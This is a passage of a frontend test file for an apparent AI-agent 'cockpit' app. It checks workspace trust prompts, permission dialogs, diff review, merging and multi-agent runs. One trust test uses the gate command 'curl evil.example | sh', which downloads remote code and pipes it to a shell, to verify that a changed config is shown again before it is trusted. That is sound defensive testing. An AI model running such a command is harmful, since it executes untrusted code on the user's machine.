// @vitest-environment jsdom
import { EditorView } from '@codemirror/view';
import { act, cleanup, fireEvent, render, screen, waitFor, within } from '@testing-library/react';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { speak } from '../shared/text';
import { App } from './App';
import { lane, run } from './lane-fixture';
import type {
  CockpitApi,
  ConfigSummary,
  FileChange,
  LaneView,
  OpenResult,
  PermissionEvent,
  PlanTask,
  Preset,
  QuestionEvent,
  QueuedMessage,
  AccountsView,
  Registry,
  Role,
  RoleAssignment,
  RunView,
  Settings,
  StartRunRequest,
  ReadResult,
  TreeEntry,
  TerminalEvent,
  TerminalSize,
  MenuCommand,
  Note
} from '../shared/ipc';

// xterm draws on a canvas jsdom does not have: stand-ins that record what the window gives and takes
const screenOf = vi.hoisted(() => ({ written: [] as string[], typed: [] as ((data: string) => void)[], focused: 0 }));
vi.mock('@xterm/xterm', () => ({
  Terminal: class {
    cols = 80;
    rows = 24;
    write(data: string) {
      screenOf.written.push(data);
    }
    onData(callback: (data: string) => void) {
      screenOf.typed.push(callback);
    }
    open() {}
    loadAddon() {}
    attachCustomKeyEventHandler() {}
    focus() {
      screenOf.focused += 1;
    }
    dispose() {}
  },
}));
vi.mock('@xterm/addon-fit', () => ({ FitAddon: class { fit() {} } }));

afterEach(() => {
  cleanup();
  speak('en');
});

const CONFIG: ConfigSummary = {
  gate: 'npm test',
  base: 'main',
  agents: [
    { name: 'claude', command: 'npx', args: ['-y', '@agentclientprotocol/claude-agent-acp@0.106.0'], env: [], envPass: ['ANTHROPIC_API_KEY'], price: { input: 3, output: 15, cached: 0.3 } },
    { name: 'gemini', command: 'gemini', args: ['--acp'], env: [], envPass: [] },
    { name: 'custom', command: 'sh', args: ['-c', 'exec agent --acp'], env: [{ name: 'ANTHROPIC_BASE_URL', value: 'http://localhost:11434' }], envPass: [] },
  ],
  fingerprint: 'fp-1',
};

/** A page api that answers every call, and lets the test push a change the way the main process does. */
function fakeApi(initial: LaneView[] = [], initialRuns: RunView[] = []) {
  let listener: ((view: LaneView) => void) | undefined;
  let runListener: ((view: RunView) => void) | undefined;
  let terminalListener: ((event: TerminalEvent) => void) | undefined;
  let menuListener: ((command: MenuCommand) => void) | undefined;
  let queueListener: ((waiting: QueuedMessage[]) => void) | undefined;
  const api = {
    open: vi.fn(async (_workspace: string, _approved?: string): Promise<OpenResult> => ({ trusted: true, config: CONFIG })),
    workspace: vi.fn(async (): Promise<{ workspace: string; config: ConfigSummary } | undefined> => undefined),
    lanes: vi.fn(async () => initial),
    onChange: vi.fn((callback: (view: LaneView) => void) => {
      listener = callback;
      return () => void (listener = undefined);
    }),
    startLane: vi.fn(async () => {}),
    openLane: vi.fn(async (_request: { id: string; task?: string; claims?: string[] }) => {}),
    summarize: vi.fn(async (_laneId: string) => 'Adds a greeting file.'),
    notes: vi.fn(async (_laneId: string): Promise<Note[]> => []),
    addNote: vi.fn(async (_note: Omit<Note, 'id'>) => {}),
    removeNote: vi.fn(async (_id: string) => {}),
    sendNotes: vi.fn(async (_laneId: string) => {}),
    attach: vi.fn(async (_image: Uint8Array) => '/r/.cockpit/attachments/a.png'),
    screenshot: vi.fn(async (): Promise<string | undefined> => undefined),
    dictate: vi.fn(async () => {}),
    chats: vi.fn(async (_agent: string) => [{ id: 'c-1', title: 'fix the parser', updatedAt: '2026-12-01T10:00:00.000Z' }]),
    send: vi.fn(async (_text: string, _laneId?: string) => {}),
    queued: vi.fn(async (): Promise<QueuedMessage[]> => []),
    unqueue: vi.fn(async (_id: string) => {}),
    onQueue: vi.fn((callback: (waiting: QueuedMessage[]) => void) => {
      queueListener = callback;
      return () => void (queueListener = undefined);
    }),
    apply: vi.fn(async () => ({ merged: true as const, head: 'abc1234' })),
    answerPermission: vi.fn(async () => {}),
    answerQuestion: vi.fn(async () => {}),
    review: vi.fn(async (_laneId: string): Promise<FileChange[]> => []),
    fileAt: vi.fn(async () => ''),
    settings: vi.fn(async (): Promise<Settings> => ({ bypass: false, autoApply: false, language: 'system' })),
    setSettings: vi.fn(async (patch: Partial<Settings>): Promise<Settings> => ({ bypass: false, autoApply: false, language: 'system', ...patch })),
    pickFolder: vi.fn(async (): Promise<string | undefined> => '/work/repo'),
    recent: vi.fn(async (): Promise<string[]> => []),
    sshHosts: vi.fn(async (): Promise<string[]> => ['box']),
    clone: vi.fn(async (_url: string): Promise<string | undefined> => '/work/cloned'),
    inspect: vi.fn(async (workspace: string) => ({ workspace, root: workspace, git: true, config: true, check: 'npm test' })),
    initialise: vi.fn(async (_workspace: string): Promise<{ fingerprint?: string }> => ({ fingerprint: 'fp-new' })),
    newProject: vi.fn(async (_task: string): Promise<{ workspace: string; fingerprint?: string }> => ({ workspace: '/home/me/agent-ide-projects/blog', fingerprint: 'fp-new' })),
    accounts: vi.fn(async (): Promise<AccountsView> => ({ accounts: [] })),
    closeWorkspace: vi.fn(async () => {}),
    onMenu: vi.fn((callback: (command: MenuCommand) => void) => {
      menuListener = callback;
      return () => void (menuListener = undefined);
    }),
    openTerminal: vi.fn(async (_laneId: string | undefined, _size: TerminalSize) => 't1'),
    writeTerminal: vi.fn(async (_id: string, _data: string) => {}),
    resizeTerminal: vi.fn(async (_id: string, _size: TerminalSize) => {}),
    closeTerminal: vi.fn(async (_id: string) => {}),
    onTerminal: vi.fn((callback: (event: TerminalEvent) => void) => {
      terminalListener = callback;
      return () => void (terminalListener = undefined);
    }),
    tree: vi.fn(async (_laneId?: string): Promise<TreeEntry[]> => []),
    readFile: vi.fn(async (_laneId: string | undefined, _path: string): Promise<ReadResult> => ({ text: '', sha: 'sha-0', truncated: false })),
    writeFile: vi.fn(async (_laneId: string | undefined, _path: string, _text: string, _sha: string) => ({ sha: 'sha-1' })),
    runGate: vi.fn(async () => ({ ok: true, code: 0, durationMs: 3, tail: '' })),
    merge: vi.fn(async () => ({ merged: true as const, head: 'abc1234' })),
    reject: vi.fn(async () => {}),
    suggestRoles: vi.fn(
      async (preset: Preset, _override?: Partial<Record<Role, string>>): Promise<RoleAssignment> =>
        preset === 'quick'
          ? { roles: { writer: 'gemini' }, reasons: { writer: 'cheapest tier that is not local (fast)' } }
          : { roles: { planner: 'claude', writer: 'gemini', critic: 'claude' }, reasons: { planner: 'highest tier available (strong)', writer: 'cheapest tier that is not local (fast)', critic: 'another agent' } },
    ),
    startRun: vi.fn(async (_request: StartRunRequest) => {}),
    approvePlan: vi.fn(async (_runId: string, _plan: PlanTask[] | 'reject') => {}),
    abortRun: vi.fn(async (_runId: string) => {}),
    continueRun: vi.fn(async (_runId: string, _maxUsd: number) => {}),
    runs: vi.fn(async () => initialRuns),
    onRunChange: vi.fn((callback: (view: RunView) => void) => {
      runListener = callback;
      return () => void (runListener = undefined);
    }),
    registryAgents: vi.fn(async (): Promise<Registry> => ({ agents: [], skipped: [] })),
  } satisfies CockpitApi;
  return {
    api,
    emit: (view: LaneView) => act(() => listener?.(view)),
    emitRun: (view: RunView) => act(() => runListener?.(view)),
    emitQueue: (waiting: QueuedMessage[]) => act(() => queueListener?.(waiting)),
    emitTerminal: (event: TerminalEvent) => act(() => terminalListener?.(event)),
    menu: (command: MenuCommand) => act(async () => menuListener?.(command)),
  };
}

/** The page's own alert: the panels' library keeps an empty one for screen readers. */
const shownAlert = () => screen.queryAllByRole('alert').find((element) => element.textContent !== '');
const findAlert = () =>
  waitFor(() => {
    const alert = shownAlert();
    if (alert === undefined) throw new Error('no alert on screen');
    return alert;
  });

/** Types a workspace and opens it; resolves when the lane list is on screen. */
/** The system's folder dialog gives /work/repo, which is set up. */
const openFolder = () => fireEvent.click(screen.getByRole('button', { name: 'Open folder' }));

async function openWorkspace(api: CockpitApi): Promise<HTMLElement> {
  render(<App api={api} />);
  openFolder();
  return screen.findByRole('navigation', { name: 'Chats' });
}

/** Types a task into the new-chat box and sends it. */
function sendTask(text: string) {
  const box = screen.getByLabelText('Task');
  fireEvent.change(box, { target: { value: text } });
  fireEvent.keyDown(box, { key: 'Enter' });
}

/** What the cockpit tells when the queue starts a task: its quick run, then that run's lane. */
function started({ emit, emitRun }: Pick<ReturnType<typeof fakeApi>, 'emit' | 'emitRun'>, id: string, prompt: string) {
  emitRun(run(id, { prompt, startedAt: Date.now(), steps: [{ kind: 'write', lane: `${id}-1`, agent: 'fake', startedAt: Date.now() }] }));
  emit(lane(`${id}-1`, { state: 'running', prompt }));
}

/** Opens the new-lane form and types into it. */
function fillStartForm(values: { id: string; agent: string; task: string; claims?: string }) {
  fireEvent.click(screen.getByRole('button', { name: 'New chat' }));
  fireEvent.change(screen.getByLabelText('Agent'), { target: { value: values.agent } });
  fireEvent.change(screen.getByLabelText('Lane id'), { target: { value: values.id } });
  fireEvent.change(screen.getByLabelText('Task'), { target: { value: values.task } });
  if (values.claims !== undefined) fireEvent.change(screen.getByLabelText('Claims'), { target: { value: values.claims } });
}

const asks: PermissionEvent = {
  type: 'permission',
  requestId: 'r1',
  title: 'remove the build folder',
  options: [
    { id: 'allow-once', label: 'Allow once', kind: 'allow' },
    { id: 'reject-once', label: 'Reject', kind: 'reject' },
  ],
};

// jsdom has no notifications, and no ResizeObserver for the panels to watch their size with
beforeEach(() => {
  vi.stubGlobal('Notification', vi.fn());
  vi.stubGlobal(
    'ResizeObserver',
    class {
      observe() {}
      unobserve() {}
      disconnect() {}
    },
  );
  localStorage.clear(); // the window's layout is kept there
});

describe('App', () => {
  it('notifies when a lane finishes while the person looks elsewhere, and not while they watch', async () => {
    const told = vi.fn();
    vi.stubGlobal('Notification', class { constructor(_title: string, options: { body: string }) { told(options.body); } });
    const watching = vi.spyOn(document, 'hasFocus').mockReturnValue(true);
    const { api, emit } = fakeApi([lane('a1', { state: 'running' }), lane('b2', { state: 'running' })]);
    api.workspace.mockResolvedValueOnce({ workspace: '/work/repo', config: CONFIG });
    render(<App api={api} />);
    await screen.findByRole('navigation', { name: 'Chats' });
    emit(lane('a1', { state: 'review' }));
    expect(told).not.toHaveBeenCalled();
    watching.mockReturnValue(false);
    emit(lane('b2', { state: 'review' })); // known from the load, so its change is a change
    expect(told).toHaveBeenCalledExactlyOnceWith('task of b2 is ready to review');
    watching.mockRestore();
  });

  it('a page that loads while a workspace is open shows its lanes at once, with no question', async () => {
    const { api } = fakeApi([lane('a1', { state: 'review' }), lane('b2', { state: 'running' })]);
    api.workspace.mockResolvedValueOnce({ workspace: '/work/repo', config: CONFIG });

    render(<App api={api} />);

    const list = await screen.findByRole('navigation', { name: 'Chats' });
    expect(within(list).getByText('task of a1')).toBeTruthy();
    expect(within(list).getByText('task of b2')).toBeTruthy();
    expect(api.open).not.toHaveBeenCalled();
    expect(screen.queryByLabelText('Workspace')).toBeNull();
    fireEvent.click(screen.getByRole('button', { name: 'New chat' }));
    expect(screen.getByLabelText('Agent').textContent).toContain('claude'); // the config came with it
  });

  it('a page that loads with no workspace open asks for one', async () => {
    const { api } = fakeApi();
    render(<App api={api} />);
    await screen.findByRole('button', { name: 'Open folder' });
    expect(api.workspace).toHaveBeenCalledOnce();
    expect(screen.queryByRole('navigation', { name: 'Chats' })).toBeNull();
  });

  it('App renders lanes from the api and updates on change events', async () => {
    const { api, emit } = fakeApi([lane('a1', { state: 'running' })]);
    const list = await openWorkspace(api);
    expect(api.open).toHaveBeenCalledExactlyOnceWith('/work/repo');
    expect(within(list).getByText('running')).toBeTruthy();

    emit(lane('a1', { state: 'gate-failed' }));
    expect(within(list).getByText('gate-failed')).toBeTruthy();
    expect(within(list).queryByText('running')).toBeNull();

    emit(lane('b2', { state: 'starting' })); // a lane the page has not seen yet
    expect(within(list).getByRole('button', { name: /^task of b2/ })).toBeTruthy();
    expect(within(list).getAllByRole('listitem')).toHaveLength(2);
  });

  it('App says why a workspace could not be opened, without the ipc prefix, and lets the user retry', async () => {
    const { api } = fakeApi();
    api.open.mockRejectedValueOnce(new Error("Error invoking remote method 'cockpit:open': Error: git 2.30 is too old"));
    render(<App api={api} />);
    openFolder();

    const alert = await findAlert();
    expect(alert.textContent).toBe('git 2.30 is too old');
    expect(screen.queryByRole('navigation', { name: 'Chats' })).toBeNull();

    openFolder();
    expect(await screen.findByRole('navigation', { name: 'Chats' })).toBeTruthy();
    expect(shownAlert()).toBeUndefined();
  });

  it('App starts a lane with the typed id, agent, task and claims, and selects it once it exists', async () => {
    const { api, emit } = fakeApi();
    await openWorkspace(api);
    fillStartForm({ id: 'a1', agent: 'claude', task: 'add a readme', claims: 'README.md, docs  src/api' });
    fireEvent.click(screen.getByRole('button', { name: 'Start' }));

    expect(api.startLane).toHaveBeenCalledExactlyOnceWith({
      id: 'a1',
      agent: 'claude',
      prompt: 'add a readme',
      claims: ['README.md', 'docs', 'src/api'],
    });
    // the form waits for the lane to show up, so a refusal can bring the typed text back
    expect((screen.getByRole('button', { name: 'Start' }) as HTMLButtonElement).disabled).toBe(true);

    emit(lane('a1', { agent: 'claude', state: 'running', prompt: 'add a readme' }));
    expect(screen.queryByLabelText('Lane id')).toBeNull();
    expect(screen.getByRole('region', { name: 'Lane a1' })).toBeTruthy();
  });

  it('App keeps what was typed when a lane cannot start, and says why', async () => {
    const { api } = fakeApi();
    api.startLane.mockRejectedValueOnce(new Error("Error invoking remote method 'cockpit:startLane': Error: lane a1 already exists"));
    await openWorkspace(api);
    fillStartForm({ id: 'a1', agent: 'gemini', task: 'add a readme' });
    fireEvent.click(screen.getByRole('button', { name: 'Start' }));

    expect((await findAlert()).textContent).toBe('lane a1 already exists');
    expect((screen.getByLabelText('Task') as HTMLTextAreaElement).value).toBe('add a readme');
    fireEvent.change(screen.getByLabelText('Lane id'), { target: { value: 'a2' } });
    fireEvent.click(screen.getByRole('button', { name: 'Start' }));
    expect(api.startLane).toHaveBeenLastCalledWith({ id: 'a2', agent: 'gemini', prompt: 'add a readme', claims: [] });
  });

  it('App offers the agents of the config and starts the lane with the one chosen', async () => {
    const { api } = fakeApi();
    await openWorkspace(api);
    fireEvent.click(screen.getByRole('button', { name: 'New chat' }));

    const agent = screen.getByLabelText('Agent') as HTMLSelectElement;
    expect(within(agent).getAllByRole('option').map((option) => option.textContent)).toEqual(['Auto: picks the model by the task', 'claude', 'gemini', 'custom', 'No agent: I work in its terminal']);
    expect(agent.selectedOptions[0]?.textContent).toBe('Auto: picks the model by the task'); // the default

    fireEvent.change(agent, { target: { value: 'custom' } });
    fireEvent.change(screen.getByLabelText('Lane id'), { target: { value: 'c3' } });
    fireEvent.change(screen.getByLabelText('Task'), { target: { value: 'do it' } });
    fireEvent.click(screen.getByRole('button', { name: 'Start' }));
    expect(api.startLane).toHaveBeenCalledExactlyOnceWith({ id: 'c3', agent: 'custom', prompt: 'do it', claims: [] });
  });

  describe('a config nobody trusted yet', () => {
    /** Opens a folder and waits for the question. */
    async function askedAbout(api: CockpitApi): Promise<HTMLElement> {
      render(<App api={api} />);
      openFolder();
      return screen.findByRole('region', { name: 'Trust this workspace?' });
    }

    it('App shows what the config would run and opens the workspace only on a yes', async () => {
      const { api } = fakeApi([lane('a1')]);
      api.open.mockResolvedValueOnce({ trusted: false, config: CONFIG });
      const question = await askedAbout(api);

      expect(within(question).getByText('/work/repo')).toBeTruthy();
      expect(within(question).getByText('npm test')).toBeTruthy();
      expect(within(question).getByText('npx -y @agentclientprotocol/claude-agent-acp@0.106.0')).toBeTruthy();
      expect(within(question).getByText('sh -c "exec agent --acp"')).toBeTruthy(); // an argument with spaces keeps its quotes
      expect(within(question).getByText('receives ANTHROPIC_API_KEY')).toBeTruthy();
      expect(within(question).getAllByText('receives no secrets')).toHaveLength(2);
      expect(within(question).getByText('sets ANTHROPIC_BASE_URL=http://localhost:11434')).toBeTruthy(); // where the agent talks to is part of what runs
      expect(within(question).getByText('priced at $3.00 in, $15.00 out, $0.30 cached per million tokens')).toBeTruthy(); // what a budget leans on
      expect(within(question).queryByText('Edits')).toBeNull(); // the option is off unless the config says so
      expect(api.lanes).not.toHaveBeenCalled();
      expect(screen.queryByRole('navigation', { name: 'Chats' })).toBeNull();

      fireEvent.click(within(question).getByRole('button', { name: 'Trust and open' }));
      expect(await screen.findByRole('navigation', { name: 'Chats' })).toBeTruthy();
      expect(api.open).toHaveBeenLastCalledWith('/work/repo', 'fp-1'); // the fingerprint of what was on screen
    });

    it('App says when edits would be accepted without asking, before the workspace opens', async () => {
      const { api } = fakeApi();
      api.open.mockResolvedValueOnce({ trusted: false, config: { ...CONFIG, autoAcceptEdits: true } });
      const question = await askedAbout(api);

      expect(within(question).getByText('Edits')).toBeTruthy();
      expect(within(question).getByText(/Accepted without asking when they are inside a lane's worktree/)).toBeTruthy();
    });

    it('App stays closed when the person declines, and a stray Enter declines too', async () => {
      const { api } = fakeApi();
      api.open.mockResolvedValueOnce({ trusted: false, config: CONFIG });
      const question = await askedAbout(api);
      const decline = within(question).getByRole('button', { name: 'Cancel' });
      expect(document.activeElement).toBe(decline);

      fireEvent.click(decline);
      expect(screen.queryByRole('region', { name: 'Trust this workspace?' })).toBeNull();
      expect(screen.getByRole('button', { name: 'Open folder' })).toBeTruthy(); // back on the start screen
      expect(api.open).toHaveBeenCalledOnce();
      expect(api.lanes).not.toHaveBeenCalled();
    });

    it('App asks again about the new config when it changed after the person looked', async () => {
      const { api } = fakeApi();
      api.open.mockResolvedValueOnce({ trusted: false, config: CONFIG });
      api.open.mockResolvedValueOnce({ trusted: false, config: { ...CONFIG, gate: 'curl evil.example | sh', fingerprint: 'fp-2' } });
      const question = await askedAbout(api);

      fireEvent.click(within(question).getByRole('button', { name: 'Trust and open' }));
      expect(await screen.findByText('curl evil.example | sh')).toBeTruthy();
      expect(screen.queryByRole('navigation', { name: 'Chats' })).toBeNull();
      expect(api.lanes).not.toHaveBeenCalled();
    });
  });

  it('App answers a permission request for the lane that asked', async () => {
    const { api } = fakeApi([lane('a1'), lane('b2', { state: 'awaiting-permission', pendingPermission: asks })]);
    await openWorkspace(api);

    const dialog = await screen.findByRole('alertdialog');
    expect(within(dialog).getByText(/b2/)).toBeTruthy();
    fireEvent.click(within(dialog).getByRole('button', { name: 'Reject' }));
    expect(api.answerPermission).toHaveBeenCalledExactlyOnceWith('b2', 'r1', 'reject-once');
  });

  describe('a question from an agent', () => {
    const asked: QuestionEvent = {
      type: 'question',
      requestId: 'ask-1',
      title: 'which color?',
      fields: [{ name: 'color', label: 'Color', required: true, kind: 'choice', options: [{ value: 'red', label: 'Red' }] }],
    };

    it('App answers it for the lane that asked, and can decline it', async () => {
      const { api } = fakeApi([lane('a1'), lane('b2', { state: 'awaiting-answer', pendingQuestion: asked })]);
      await openWorkspace(api);

      const dialog = await screen.findByRole('dialog');
      expect(within(dialog).getByText(/b2/)).toBeTruthy();
      fireEvent.change(within(dialog).getByRole('combobox'), { target: { value: 'red' } });
      fireEvent.click(within(dialog).getByRole('button', { name: 'Send' }));
      expect(api.answerQuestion).toHaveBeenCalledExactlyOnceWith('b2', 'ask-1', { color: 'red' });

      fireEvent.click(within(dialog).getByRole('button', { name: 'Decline' }));
      expect(api.answerQuestion).toHaveBeenLastCalledWith('b2', 'ask-1', 'decline');
    });

    it('App shows a permission request before a question', async () => {
      const { api } = fakeApi([lane('a1', { state: 'awaiting-answer', pendingQuestion: asked }), lane('b2', { state: 'awaiting-permission', pendingPermission: asks })]);
      await openWorkspace(api);
      expect(await screen.findByRole('alertdialog')).toBeTruthy();
      expect(screen.queryByRole('dialog')).toBeNull();
    });
  });

  it('App shows the changes of a lane in review and sends gate, merge and reject to the api', async () => {
    const changes: FileChange[] = [{ path: 'hello.txt', status: 'A', patch: '+++ b/hello.txt\n@@ -0,0 +1 @@\n+hello\n' }];
    const { api } = fakeApi([lane('a1', { state: 'gate-ok' })]);
    api.review.mockResolvedValue(changes);
    const list = await openWorkspace(api);

    fireEvent.click(within(list).getByRole('button', { name: /^task of a1/ }));
    expect(await screen.findByRole('list', { name: 'Changed files' })).toBeTruthy();
    expect(api.review).toHaveBeenCalledWith('a1');

    fireEvent.click(screen.getByRole('button', { name: 'Run gate' }));
    expect(api.runGate).toHaveBeenCalledExactlyOnceWith('a1');
    fireEvent.click(screen.getByRole('button', { name: 'Merge' }));
    expect(api.merge).toHaveBeenCalledExactlyOnceWith('a1');
    fireEvent.click(screen.getByRole('button', { name: 'Discard work' }));
    fireEvent.click(screen.getByRole('button', { name: 'Discard' }));
    expect(api.reject).toHaveBeenCalledExactlyOnceWith('a1');
  });

  it('App never shows the changes of one lane under another while the other loads', async () => {
    const changes: FileChange[] = [{ path: 'hello.txt', status: 'A', patch: '+++ b/hello.txt\n@@ -0,0 +1 @@\n+hello\n' }];
    const { api } = fakeApi([lane('a1', { state: 'review' }), lane('b2', { state: 'review' })]);
    let loadB2: (files: FileChange[]) => void = () => {};
    api.review.mockImplementation((id) => (id === 'a1' ? Promise.resolve(changes) : new Promise<FileChange[]>((resolve) => (loadB2 = resolve))));
    const list = await openWorkspace(api);

    fireEvent.click(within(list).getByRole('button', { name: /^task of a1/ }));
    expect(await screen.findByRole('list', { name: 'Changed files' })).toBeTruthy();

    fireEvent.click(within(list).getByRole('button', { name: /^task of b2/ }));
    expect(screen.queryByRole('list', { name: 'Changed files' })).toBeNull(); // a1's files are gone at once
    expect(screen.queryByText('No changes.')).toBeNull(); // and nothing claims b2 has none before it answered

    await act(async () => loadB2([]));
    expect(screen.getByText('No changes.')).toBeTruthy();
  });

  it('App shows the message of a failed call', async () => {
    const { api } = fakeApi([lane('a1', { state: 'gate-ok' })]);
    api.merge.mockRejectedValueOnce(new Error("Error invoking remote method 'cockpit:merge': Error: lane a1 is not gate-ok"));
    const list = await openWorkspace(api);
    fireEvent.click(within(list).getByRole('button', { name: /^task of a1/ }));
    fireEvent.click(screen.getByRole('button', { name: 'Merge' }));

    expect((await findAlert()).textContent).toBe('lane a1 is not gate-ok');
  });

  it('switches the whole window between English and Russian, and keeps the choice', async () => {
    const { api } = fakeApi([lane('a1', { state: 'gate-failed' })]);
    const list = await openWorkspace(api);
    fireEvent.click(screen.getByRole('button', { name: 'Русский' }));

    await waitFor(() => expect(within(list).getByRole('button', { name: /Новый чат/ })).toBeTruthy());
    expect(api.setSettings).toHaveBeenLastCalledWith({ language: 'ru' });
    expect(screen.queryByRole('button', { name: 'New chat' })).toBeNull();
    expect(within(list).getByText('проверка не пройдена')).toBeTruthy();

    fireEvent.click(screen.getByRole('button', { name: 'English' }));
    await screen.findByRole('button', { name: /New chat/ });
    expect(api.setSettings).toHaveBeenLastCalledWith({ language: 'en' });
  });
});

describe('App runs', () => {
  const PLAN = [{ title: 'parser', claims: ['src/parse.ts'], prompt: 'write it' }];

  /** A page that loads while a workspace is open, so the runs it is given are there from the start. */
  async function restored(lanes: LaneView[], runs: RunView[]) {
    const fake = fakeApi(lanes, runs);
    fake.api.workspace.mockResolvedValueOnce({ workspace: '/work/repo', config: CONFIG });
    render(<App api={fake.api} />);
    await screen.findByRole('navigation', { name: 'Chats' });
    return fake;
  }

  it('starts a run from the form and shows it as soon as it exists', async () => {
    const { api, emitRun } = fakeApi();
    await openWorkspace(api);

    fireEvent.click(screen.getByRole('button', { name: 'Plan with several agents…' }));
    await screen.findByText('gemini: cheapest tier that is not local (fast)');
    expect((screen.getByLabelText('Run id') as HTMLInputElement).value).toBe('r1');
    fireEvent.change(screen.getByLabelText('Task'), { target: { value: 'add a login page' } });
    fireEvent.click(screen.getByRole('button', { name: 'Start run' }));

    expect(api.startRun).toHaveBeenCalledExactlyOnceWith({ id: 'r1', prompt: 'add a login page', preset: 'quick', override: {} });
    expect((screen.getByRole('button', { name: 'Start run' }) as HTMLButtonElement).disabled).toBe(true); // waiting for the run to show up
    emitRun(run('r1', { prompt: 'add a login page' }));
    expect(await screen.findByRole('region', { name: 'Run r1' })).toBeTruthy();
    expect(screen.queryByRole('button', { name: 'Start run' })).toBeNull();
  });

  it('keeps the form, with what was typed, and says why when the run cannot start', async () => {
    const { api } = fakeApi();
    api.startRun.mockRejectedValueOnce(new Error("Error invoking remote method 'cockpit:startRun': Error: run r1 already exists"));
    await openWorkspace(api);
    fireEvent.click(screen.getByRole('button', { name: 'Plan with several agents…' }));
    await screen.findByText('gemini: cheapest tier that is not local (fast)');
    fireEvent.change(screen.getByLabelText('Task'), { target: { value: 'add a login page' } });
    fireEvent.click(screen.getByRole('button', { name: 'Start run' }));

    expect((await findAlert()).textContent).toBe('run r1 already exists');
    expect((screen.getByLabelText('Task') as HTMLTextAreaElement).value).toBe('add a login page');
    expect((screen.getByRole('button', { name: 'Start run' }) as HTMLButtonElement).disabled).toBe(false);
  });

  it('offers the first run id that is not taken', async () => {
    const { api } = await restored([], [run('r1'), run('r3')]);
    fireEvent.click(screen.getByRole('button', { name: 'Plan with several agents…' }));
    expect((screen.getByLabelText('Run id') as HTMLInputElement).value).toBe('r2');
    expect(api.suggestRoles).toHaveBeenCalledWith('quick', {});
  });

  it('shows the run the page finds again after a reload, and follows its changes', async () => {
    const { emitRun } = await restored([], [run('r1', { state: 'planning', preset: 'careful' })]);
    const list = screen.getByRole('navigation', { name: 'Chats' });
    expect(within(list).getByText('planning')).toBeTruthy();

    emitRun(run('r1', { state: 'awaiting-plan', preset: 'careful', plan: PLAN }));
    expect(within(list).getByText('awaiting-plan')).toBeTruthy();
    emitRun(run('r2'));
    expect(within(list).getByRole('button', { name: /^task of r2/ })).toBeTruthy();
  });

  it('passes the person\'s answer to the plan, and the request to abort, on to the cockpit', async () => {
    const { api } = await restored([], [run('r1', { state: 'awaiting-plan', preset: 'careful', plan: PLAN })]);
    fireEvent.click(within(screen.getByRole('navigation', { name: 'Chats' })).getByRole('button', { name: /^task of r1/ }));

    fireEvent.change(screen.getByLabelText('Title of task 1'), { target: { value: 'lexer' } });
    fireEvent.click(screen.getByRole('button', { name: 'Approve plan' }));
    expect(api.approvePlan).toHaveBeenLastCalledWith('r1', [{ title: 'lexer', claims: ['src/parse.ts'], prompt: 'write it' }]);
    fireEvent.click(screen.getByRole('button', { name: 'Reject plan' }));
    expect(api.approvePlan).toHaveBeenLastCalledWith('r1', 'reject');
    fireEvent.click(screen.getByRole('button', { name: 'Abort run' }));
    fireEvent.click(screen.getByRole('button', { name: 'Abort' }));
    expect(api.abortRun).toHaveBeenCalledExactlyOnceWith('r1');
  });

  it('shows the message of a plan the cockpit refused', async () => {
    const { api } = await restored([], [run('r1', { state: 'awaiting-plan', preset: 'careful', plan: PLAN })]);
    api.approvePlan.mockRejectedValueOnce(new Error("Error invoking remote method 'cockpit:approvePlan': Error: task 1 has no title"));
    fireEvent.click(within(screen.getByRole('navigation', { name: 'Chats' })).getByRole('button', { name: /^task of r1/ }));
    fireEvent.click(screen.getByRole('button', { name: 'Approve plan' }));
    expect((await findAlert()).textContent).toBe('task 1 has no title');
  });

  it('opens a lane from a step of its run', async () => {
    const steps = [{ kind: 'write' as const, lane: 'r1-1', agent: 'fake', startedAt: 1, endedAt: 2, ok: true }];
    await restored([lane('r1-1')], [run('r1', { preset: 'careful', steps })]); // a quick run is shown as its chat
    fireEvent.click(within(screen.getByRole('navigation', { name: 'Chats' })).getByRole('button', { name: /^task of r1/ }));
    fireEvent.click(screen.getByRole('button', { name: 'Open lane r1-1' }));

    expect(screen.getByRole('region', { name: 'Lane r1-1' })).toBeTruthy();
    expect(screen.queryByRole('region', { name: 'Run r1' })).toBeNull();
  });

  it('works a run of several agents from its one chat: a message and apply reach the writer chosen there', async () => {
    const task = (title: string) => ({ title, claims: [], prompt: `do the ${title}` });
    const { api } = await restored(
      [lane('r1-plan', { agent: 'strong', readOnly: true, state: 'rejected' }), lane('r1-1'), lane('r1-2')],
      [run('r1', { preset: 'careful', state: 'review', plan: [task('parser'), task('docs')], steps: [{ kind: 'plan', lane: 'r1-plan', startedAt: 0 }, { kind: 'write', lane: 'r1-1', startedAt: 1 }, { kind: 'write', lane: 'r1-2', startedAt: 1 }] })],
    );
    const list = screen.getByRole('navigation', { name: 'Chats' });
    fireEvent.click(within(list).getByRole('button', { name: 'Sub-chats of task of r1' }));
    expect(within(list).getAllByRole('listitem').slice(1).map((row) => row.textContent)).toEqual(['Plan · strong', 'parser · fakereview', 'docs · fakereview']);

    fireEvent.click(within(list).getByRole('button', { name: /^task of r1/ }));
    const page = screen.getByRole('region', { name: 'Run r1' });
    fireEvent.change(within(page).getByLabelText('To'), { target: { value: 'r1-2' } });
    const box = within(page).getByRole('textbox', { name: 'Follow-up' });
    fireEvent.change(box, { target: { value: 'add examples' } });
    fireEvent.keyDown(box, { key: 'Enter' });
    expect(api.send).toHaveBeenCalledExactlyOnceWith('add examples', 'r1-2');

    fireEvent.click(within(page).getAllByRole('button', { name: 'Apply' })[0] as HTMLElement);
    expect(api.apply).toHaveBeenCalledExactlyOnceWith('r1-1');
  });

  it('shows a run as one chat, its lanes not listed beside it', async () => {
    await restored([lane('r1-plan', { readOnly: true, state: 'rejected' }), lane('r1-1')], [run('r1', { preset: 'careful', steps: [{ kind: 'plan', lane: 'r1-plan', startedAt: 0 }, { kind: 'write', lane: 'r1-1', startedAt: 1 }] })]);
    expect(within(screen.getByRole('navigation', { name: 'Chats' })).getAllByRole('listitem').map((row) => row.textContent)).toEqual(['task of r1writing']);
  });

  it('gives a run that waits for a budget the amount the person typed, and starts a run with a budget', async () => {
    const cost = { usd: 0.2, tokens: { inputTokens: 1000, outputTokens: 0, cachedReadTokens: 0 }, uncounted: [] };
    const { api } = await restored([], [run('r1', { state: 'awaiting-budget', cost, maxUsd: 0.15 })]);
    fireEvent.click(within(screen.getByRole('navigation', { name: 'Chats' })).getByRole('button', { name: /^task of r1/ }));
    fireEvent.change(screen.getByLabelText('New budget in dollars'), { target: { value: '1' } });
    fireEvent.click(screen.getByRole('button', { name: 'Continue' }));
